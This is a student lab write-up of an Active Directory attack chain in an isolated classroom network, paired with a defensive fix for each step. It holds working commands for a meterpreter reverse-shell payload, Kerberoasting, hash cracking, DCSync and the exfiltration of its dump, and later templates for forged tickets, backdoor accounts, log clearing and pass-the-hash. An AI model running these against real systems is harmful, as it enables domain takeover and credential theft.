# SEC-335 WS08 Lab: Active Directory Attack & Post-Exploitation
 
**Domain:** `ws08.local` (NetBIOS `WS08`), Windows Server 2025 functional level, SID `S-1-5-21-308431957-3598334045-657958698`
**Targets:** DC `ws08-dc` `192.168.77.53` · workstation `ws08-win11` `192.168.77.100` (isolated classroom mesh `192.168.77.0/24`, in scope **only**)
**Attacker box:** Kali Linux `192.168.77.60`: impacket, Metasploit, john, hashcat, faketime
**Starter account:** `student01` (low-privilege domain user) · foothold context `WS08\Docker`
 
> Expected values below come from the lab guide. Confirm each one against your own output before submitting.
 
---
 
## Task 1: Lab Access & Tool Check
 
**Goal:** Prove my position on the mesh and confirm the DC ports that every later attack depends on, before touching anything.
 
**Steps**
1. Logged into the Kali VM through Proxmox and confirmed the mesh IP with `hostname -I`.
2. Pinged the DC and probed the three attack-surface ports:
   ```bash
   ping -c 2 -W 2 192.168.77.53
   nc -z -v -w 3 192.168.77.53 88
   nc -z -v -w 3 192.168.77.53 389
   nc -z -v -w 3 192.168.77.53 445
   ```
3. Wrote `/tmp/krb5.conf` to pin Kerberos to `192.168.77.53` with no DNS lookups, and exported `KRB5_CONFIG=/tmp/krb5.conf`.
4. RDP'd into the workstation: `xfreerdp /v:192.168.77.100 /u:Docker /p:admin /cert:ignore`.
5. Drew the three-machine map from memory.
 
**Evidence**
 
mesh IP and all three port probes succeeding
![T01-01-position-probes](screenshots/T01-01-position-probes.png)
 
`/tmp/krb5.conf` in place
![T01-02-krb5-conf](screenshots/T01-02-krb5-conf.png)
 
RDP session on ws08-win11
![T01-03-rdp-win11](screenshots/T01-03-rdp-win11.png)
 
hand-drawn three-machine map
![T01-04-network-map](screenshots/T01-04-network-map.png)
 
**What each open port enables**
 
| Port | Service | Attack class it unlocks |
|---|---|---|
| 88 | Kerberos | TGT/TGS attacks: roasting, Golden and Silver Tickets |
| 389 | LDAP | Directory enumeration: users, SPNs, group membership |
| 445 | SMB | Shares, remote execution (psexec/smbexec), payload staging |
 
**Scope and evidence rules:** Only `192.168.77.0/24` is in scope. Every step is recorded with the command, the output, and what it reveals to an attacker.
 
---
 
## Task 2: Kerberos in My Own Words
 
**Goal:** Redraw the AS/TGS exchange from memory so every later attack can be explained as a lie told to one step of it.
 
**Evidence**
 
AS-REQ/AS-REP → TGS-REQ/TGS-REP → AP-REQ, with the krbtgt key and service-account key labeled
![T02-01-kerberos-diagram](screenshots/T02-01-kerberos-diagram.png)
 
**Key points**
- The **TGT** is signed with the **krbtgt key**. The **service ticket** is encrypted with the **service account's key**.
- **The PAC** claims who I am (user RID and group memberships). The KDC signs it with the **krbtgt key**, and services trust it because of that signature.
- **Why any user can kerberoast any SPN:** in TGS-REQ the KDC never checks whether I'm allowed to use the service. It just encrypts the ticket with the service account's password-derived key and hands it over.
 
---
 
## Task 3: Initial Access: Catch the Callback
 
**Goal:** Get code execution on the workstation with a reverse payload that calls back to Kali. ATT&CK: T1566 / T1204.
 
**Steps**
1. Built the payload:
   ```bash
   msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.77.60 LPORT=4444 -f exe -o update.exe
   ```
2. Started the listener as a background job:
   ```bash
   msfconsole -q -x 'use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST 192.168.77.60; set LPORT 4444; run -j'
   ```
3. Delivered `update.exe` to `C:\Users\Public` on ws08-win11 and ran it.
4. Interacted with the session and ran `sysinfo` and `getuid`.
 
**Evidence**
 
payload built
![T03-01-msfvenom-build](screenshots/T03-01-msfvenom-build.png)
 
`Meterpreter session 1 opened`
![T03-02-session-opened](screenshots/T03-02-session-opened.png)
 
`sysinfo` and `getuid` showing `WS08\Docker`
![T03-03-sysinfo-getuid](screenshots/T03-03-sysinfo-getuid.png)
 
**Callback four-tuple:** `192.168.77.100:_____ → 192.168.77.60:4444`
 
**What this enables:** An interactive in-memory agent inside the network. The connection is outbound from the victim, so inbound firewall rules and NAT don't matter. It gives no domain power yet: `WS08\Docker` is a local account on one box.
 
**Fix:** Application allow-listing to block unknown binaries, egress filtering so the callback can't leave, EDR for in-memory staging, and user training.
 
---
 
## Task 4: Recon: Find the Planted Mistake
 
**Goal:** Answer three questions from the foothold: where the DC is, who runs the domain, and which accounts are attackable.
 
**Steps** (ws08-win11, as a low-privilege user)
```powershell
whoami
nltest /dsgetdc:ws08.local
net group "Domain Admins" /domain
(Get-ADUser -Filter {ServicePrincipalNames -like "*"} -Properties ServicePrincipalNames -Server 192.168.77.53).SamAccountName
```
 
**Evidence**
 
identity and DC location
![T04-01-whoami-nltest](screenshots/T04-01-whoami-nltest.png)
 
Domain Admins listing with `svc_backup` in it
![T04-02-domain-admins](screenshots/T04-02-domain-admins.png)
 
SPN account list
![T04-03-spn-list](screenshots/T04-03-spn-list.png)
 
**Results**
 
| Account | SPN | Privileged? |
|---|---|---|
| `svc_sql` | `MSSQLSvc/ws08-sql.ws08.local:1433` | no |
| `svc_iis` | `HTTP/intranet.ws08.local` | no |
| `svc_backup` | `HTTP/ws08-backup.ws08.local` | **Domain Admins** |
 
**The planted mistake:** `svc_backup` is a service account with an SPN **and** Domain Admin rights.
 
**What this is worth to an attacker:** Any domain user can request a service ticket for `svc_backup` and crack it offline. If its password is weak, that one crack is a Domain Admin credential, which means DCSync, then the krbtgt key, then forged tickets for the whole domain. Service account passwords are rarely rotated and never typed by a human who would object to complexity, which makes them the softest privileged target.
 
**Fix:** No admin rights and no SPNs on service accounts. Alert whenever a service account joins a privileged group.
 
---
 
## Task 5: Kerberoasting: Capture the Hashes
 
**Goal:** Request service tickets for all three SPN accounts purely to capture the encrypted replies for offline cracking. ATT&CK: T1558.003.
 
**Steps**
1. From the foothold, roasted with the pre-staged Rubeus:
   ```cmd
   C:\Tools\rubeus.exe kerberoast /domain:ws08.local /dc:192.168.77.53 /creduser:ws08.local\student01 /credpassword:ChamplainWaze! /nowrap /outfile:C:\Users\Public\tgs.txt
   ```
2. Tried impacket from Kali as well:
   ```bash
   faketime '<DC time>' impacket-GetUserSPNs ws08.local/student01:'ChamplainWaze!' -dc-ip 192.168.77.53 -request
   ```
   The listing worked, but `-request` returned `KDC_ERR_ETYPE_NOSUPP` on this 2025 KDC, so I switched to Rubeus. _(Remove this if impacket worked for you.)_
3. Pulled the hashes to Kali over meterpreter: `download C:\\Users\\Public\\tgs.txt /tmp/tgs.txt`.
 
**Evidence**
 
Rubeus: `Total kerberoastable users : 3` and three `$krb5tgs$23$` hashes
![T05-01-rubeus-roast](screenshots/T05-01-rubeus-roast.png)
 
impacket `-request` failing with `KDC_ERR_ETYPE_NOSUPP`
![T05-02-impacket-etype-quirk](screenshots/T05-02-impacket-etype-quirk.png)
 
`/tmp/tgs.txt` on Kali with all three hashes
![T05-03-tgs-file](screenshots/T05-03-tgs-file.png)
 
**Captured hashes**
 
| Account | SPN | etype |
|---|---|---|
| `svc_sql` | `MSSQLSvc/ws08-sql.ws08.local:1433` | 23 (RC4) |
| `svc_iis` | `HTTP/intranet.ws08.local` | 23 (RC4) |
| `svc_backup` | `HTTP/ws08-backup.ws08.local` | 23 (RC4) |
 
**One hash, field by field**
```
$krb5tgs$23$*svc_sql$ws08.local$MSSQLSvc/ws08-sql.ws08.local:1433@ws08.local*$<checksum>$<encrypted blob>
 |        |   |       |          |                                              |          |
 format   |   account realm      SPN the ticket was for                         integrity  RC4 ciphertext, key = MD4(password)
          etype 23 = RC4-HMAC-MD5
```
 
**Impact:** The password being brute-forced is the **service account's**, not mine. That's the whole attack: a low-privilege user collects ciphertext that is only as strong as a privileged account's password. On the network, it looks like three ordinary ticket requests.
 
**Fix:** gMSA for service accounts (120-bit auto-rotated passwords), AES-only Kerberos, and no SPNs on privileged accounts.
 
---
 
## Task 6: Crack the Hashes
 
**Goal:** Turn the captured ciphertext into plaintext passwords offline.
 
**Steps**
```bash
john --wordlist=/tmp/pass.txt --format=krb5tgs /tmp/tgs.txt
john --show --format=krb5tgs /tmp/tgs.txt
# same attack with hashcat (CPU mode)
hashcat -m 13100 -a 0 /tmp/tgs.txt /tmp/pass.txt -D 1
hashcat -m 13100 /tmp/tgs.txt --show
```
 
**Evidence**
 
cracking run
![T06-01-john-crack](screenshots/T06-01-john-crack.png)
 
`--show` with `0 left`
![T06-02-show-0-left](screenshots/T06-02-show-0-left.png)
 
**Results** (time to crack: ______)
 
| Account | SPN | Password |
|---|---|---|
| `svc_sql` | `MSSQLSvc/ws08-sql.ws08.local:1433` | `sunshine1!` |
| `svc_iis` | `HTTP/intranet.ws08.local` | `chocolate1!` |
| `svc_backup` (**Domain Admin**) | `HTTP/ws08-backup.ws08.local` | `trustno1!` |
 
**Why this generated no domain events:** Each guess is tested locally by deriving its RC4 key and checking it against the ticket. Nothing is sent to the domain, so there are no 4625 failed logons, no lockouts, and no KDC traffic. The only detection chance was the ticket request in Task 5.
 
**Impact:** One service password is now a Domain Admin credential.
 
**Fix:** Long, random, rotated service passwords (gMSA) are the only real defense against offline cracking. Killing RC4 forces attackers onto the slow AES mode (hashcat 19700).
 
---
 
## Task 7: DCSync: Extract the Domain Keys
 
**Goal:** Use `svc_backup`'s replication rights to pull every key in the domain over the network, pivoting through ws08-win11. ATT&CK: T1003.006.
 
**Steps**
1. Routed through the meterpreter session to put myself inside the network:
   ```text
   run autoroute -s 192.168.77.0/24
   run autoroute -p
   ```
2. Ran the DCSync from the pivot as `svc_backup`:
   ```cmd
   impacket-secretsdump "ws08.local/svc_backup:trustno1!@192.168.77.53" > C:\Users\Public\dump.txt
   ```
3. Pulled the dump home over the C2 channel: `download C:\\Users\\Public\\dump.txt /tmp/dump.txt`.
4. Isolated the keys I need on Kali:
   ```bash
   grep -E '^krbtgt|^WS08-DC\$|^svc_backup' /tmp/dump.txt
   ```
 
**Evidence**
 
route through the session
![T07-01-autoroute](screenshots/T07-01-autoroute.png)
 
secretsdump running from ws08-win11
![T07-02-secretsdump-pivot](screenshots/T07-02-secretsdump-pivot.png)
 
meterpreter `download` of the dump
![T07-03-download-dump](screenshots/T07-03-download-dump.png)
 
the krbtgt, WS08-DC$ and svc_backup lines
![T07-04-key-lines](screenshots/T07-04-key-lines.png)
 
**Key lines**
 
| Line | RID | What it is | What it unlocks |
|---|---|---|---|
| `krbtgt` (NT + aes256) | 502 | The KDC's signing key | **Golden Ticket** (Task 8) |
| `WS08-DC$` (NT + aes256) | ____ | The DC's machine account key | **Silver Ticket** (Task 9) |
| `svc_backup` (NT) | ____ | A live Domain Admin hash | **Pass-the-Hash** (Task 12) |
 
**Why DCSync is hard to spot:** secretsdump speaks MS-DRSR, the same replication protocol two DCs use to stay in sync. Nothing runs on the DC: no agent, no service, no files. The traffic looks like the directory doing its job, and the only anomaly is that the requester isn't a domain controller. Running it as SYSTEM on the workstation fails with `GetNCChanges: 0x000020f7`, because the right comes from `svc_backup`'s Domain Admin membership.
 
**Fix:** Alert on Event 4662 with the replication GUIDs (`1131f6ad-…`, `89e95b76-…`) from any non-DC host. Tier admin accounts. Treat any exposed DA credential as compromised and rotate krbtgt twice.
 
---
 
## Task 8: Golden Ticket: Forge & Use
 
**Goal:** _(one line — what you're forging and why)_ ATT&CK: T1558.001.
 
**Steps**
1. _(get the DC time; e.g. `net time \\ws08-dc`)_
2. _(forge the ticket — your `faketime … impacket-ticketer` line from the lab guide)_
3. _(inspect it with `describeTicket`)_
4. _(use it with `smbclient -k -no-pass` to list the DC's C$)_
 
> Note any quirk you hit (e.g. RC4 `-nthash` rejected → forge with `-aesKey`; clock-skew `faketime` workaround).
 
**Evidence**
 
DC clock / skew evidence
![T08-01-dc-time](screenshots/T08-01-dc-time.png)
 
ticket forged
![T08-02-ticketer-forge](screenshots/T08-02-ticketer-forge.png)
 
describeTicket: user, RID 500, group 512, ~10-year Endtime
![T08-03-describeticket](screenshots/T08-03-describeticket.png)
 
DC C$ listing taken with no credentials
![T08-04-c-share-listing](screenshots/T08-04-c-share-listing.png)
 
**Annotated claims:** `-user-id 500` = ______ · `-groups 512` = ______ · `-aesKey` = ______ · lifetime = ______
 
**Impact:** _(what this gives an attacker; why password resets don't kill it; the only cure)_
 
**Fix:** _(krbtgt double rotation; detect impossible lifetimes and 4769 without a preceding 4768)_
 
---
 
## Task 9: Silver Ticket: Forge & Use
 
**Goal:** _(one line)_ ATT&CK: T1558.002.
 
**Steps**
1. _(extract the `WS08-DC$` machine key from the dump)_
2. _(back up the golden ccache first, then forge the `cifs/ws08-dc.ws08.local` silver)_
3. _(confirm with `describeTicket`)_
 
> Note the SMB-use quirk if you hit it (`STATUS_MORE_PROCESSING_REQUIRED`): the forge + describeTicket is the evidence.
 
**Evidence**
 
WS08-DC$ machine key lines
![T09-01-dc-machine-key](screenshots/T09-01-dc-machine-key.png)
 
silver forged with `-spn cifs/...`
![T09-02-silver-forge](screenshots/T09-02-silver-forge.png)
 
describeTicket: Service Name + etype 18
![T09-03-describeticket-silver](screenshots/T09-03-describeticket-silver.png)
 
_(optional)_ SMB-use quirk
![T09-04-smb-quirk](screenshots/T09-04-smb-quirk.png)
 
**Golden vs. silver (one paragraph):** _(forges which step; signed with which key; scope; KDC contact; which suits a one-time grab vs. long-term residency)_
 
**Impact:** _(fill in)_
 
**Fix:** _(rotate machine/service passwords; hunt service logons with no Kerberos pedigree)_
 
---
 
## Task 10: Windows-Side: Ticket Injection
 
**Goal:** _(one line — forge + inject on the desktop so the session acts as domain Administrator)_
 
**Steps**
1. _(run mimikatz interactively on the ws08-win11 desktop — forge with `/ptt`)_
2. _(verify with `klist`)_
3. _(write `golden.txt` to the DC's C$)_
 
> Note: the lab guide's `/krbtgt:<NT hash>` (RC4) is rejected by this KDC → use `/aes256:<krbtgt aes256>`. Run interactively, not under WinRM.
 
**Evidence**
 
golden ticket submitted (mimikatz `/ptt`)
![T10-01-mimikatz-ptt](screenshots/T10-01-mimikatz-ptt.png)
 
klist showing the forged ticket (mark it)
![T10-02-klist-forged](screenshots/T10-02-klist-forged.png)
 
`dir \\ws08-dc\c$\golden.txt` proof
![T10-03-golden-txt](screenshots/T10-03-golden-txt.png)
 
**Impact:** _(why injection leaves more forensic evidence than file-based use on Kali)_
 
**Fix:** _(`klist purge` during cleanup; scan ticket caches for impossible lifetimes)_
 
---
 
## Task 11: Post-Exploitation: The Checklist
 
**Goal:** _(one line)_ ATT&CK: T1136 / T1078 / T1053.005.
 
**Steps** (ticket injected)
1. _(create `ws08backdoor`, add to Domain Admins, verify)_
2. _(create the `WindowsUpdateCheck` scheduled task on the DC)_
3. _(one objective-4 or -5 action: loot hunt or staging)_
 
> Do **not** actually clear the Security log on the shared DC. Record the `wevtutil cl Security` command in the journal only.
 
**Evidence**
 
backdoor account created + added to DA
![T11-01-backdoor-created](screenshots/T11-01-backdoor-created.png)
 
Domain Admins listing containing ws08backdoor
![T11-02-domain-admins-backdoor](screenshots/T11-02-domain-admins-backdoor.png)
 
schtasks query against ws08-dc
![T11-03-schtask-dc](screenshots/T11-03-schtask-dc.png)
 
loot-hunt / staging output
![T11-04-loot-action](screenshots/T11-04-loot-action.png)
 
**Action → artifact table**
 
| Action | Objective | Command | Artifact (event ID) |
|---|---|---|---|
| Backdoor user | Persistence | | 4720 |
| Add to Domain Admins | Escalation | | 4728 / 4732 |
| DC scheduled task | Persistence | | 4698 |
| Loot hunt | Objective | | 5140 / 5145 |
| Log clearing _(journal only, not run)_ | Defense evasion | `wevtutil cl Security` | 1102 |
 
**Impact:** _(fill in)_
 
**Fix:** _(monitor 4720/4732 by non-admins and 4698 on servers; audit share access; alert on 1102)_
 
---
 
## Task 12: Pass-the-Hash
 
**Goal:** _(one line — open a session on the DC with only `svc_backup`'s NT hash)_ ATT&CK: T1550.002.
 
> Run this **before** any password reset in Task 11 — a reset makes the hash useless.
 
**Steps**
1. _(pull `svc_backup`'s NT hash from the dump)_
2. _(authenticate with hash only — your `impacket-smbexec -hashes :<NT> …` or msfconsole psexec line)_
3. _(confirm `whoami` / `hostname` on the DC)_
 
**Evidence**
 
hash-only session opened on the DC
![T12-01-pth-session](screenshots/T12-01-pth-session.png)
 
**Why the NT hash = password:** _(one sentence — SMB/NTLM uses the NT hash directly, and it's the RC4 Kerberos key)_
 
**Impact:** _(fill in)_
 
**Fix:** _(reduce NTLM; tier admin credentials; LAPS; rotate exposed accounts)_
 